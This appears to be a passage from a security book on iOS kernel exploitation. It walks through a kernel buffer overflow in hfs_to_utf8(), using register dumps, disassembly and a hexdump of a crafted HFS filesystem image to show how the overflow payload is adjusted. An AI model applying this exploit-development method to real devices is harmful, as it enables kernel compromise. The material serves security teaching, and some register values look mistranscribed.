```
r0: 0x00000041 r1: 0x00000000 r2: 0x00000000 r3: 0x000000ff
r4: 0x00570057 r5: 0x00540053 r6: 0x00570155 r7: 0x0cdbf5720
r8: 0xcdbfb738 r9: 0x00000000 r10: 0x0000003a r11: 0x00000000
12: 0x00000000 sp: 0xcdbfb6e0 lr: 0x8011c47c pc: 0x8009006a
cpsr: 0x80000033 fsr: 0x00000005 far: 0x0570057
```

As you can see, the panic is due to an invalid memory access at address 0x570057, which is equal to the value of the R4 register. You can also see that the registers R4, R5, and R6 are controlled by the buffer overflow. However, you do not control the program counter PC, and therefore should have a look at the code near PC and also LR:

```
80090066 CMP R4, R6
80090068 BCS loc_80090120
8009006A CODE XREF: _utf8_encode+192
8009006A loc_8009006A: ; CODE XREF: _utf8_encode+192
8009006A STRB.W R0, [R4], #1
8009006E B loc_8008FFD6
```

As expected, the instruction at the PC tries to write to the R4 register and therefore causes the kernel panic. You can also see that you are within the function utf8_encode(), which is not the place you wanted to end up. By checking the code around LR you see that the call came from hfs_to_utf8(), which was expected:

```
8011C476 MOVS R5, #0x3A
8011C478 STR R5, [SP, #0xB8+var_B4]
8011C47A BL __utf8_encode
8011C47E CMP R0, #0x3F
8011C480 MOV R4, R0
```

From the source code you can see that you reach this code path only if the variable uniCount is not zero. This variable is overwritten by the buffer overflow, and therefore you can adjust your payload to fill it with a value of zero. The stack layout at the time of the overflow is shown in Figure 9-6.

By looking at the stack layout, you can figure out where in the payload you have to change bytes in order to preset the values of uniCount, R4 to R7, and the program counter in PC:

```
$ hexdump -C exploit_improved.hfs
00000000 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 |..............|
.
00000400 42 44 00 00 00 00 00 00 00 00 01 00 00 00 00 00 |BD............|
00000410 00 00 00 00 00 00 00 02 00 00 00 00 00 00 00 00 |..............|
00000420 00 00 00 00 60 58 58 58 58 58 58 58 58 58 58 58 |....XXXXXXXXXX|
00000430 58 58 58 58 58 58 58 58 58 58 58 58 58 58 58 58 |XXXXXXXXXXXXXX|
00000440 58 58 58 58 58 58 58 58 58 58 58 58 58 58 58 58 |XXXXXXXXXXXXXX|
00000450 58 58 58 58 58 58 58 58 58 58 58 58 58 58 58 58 |XXXXXXXXXXXXXX|
```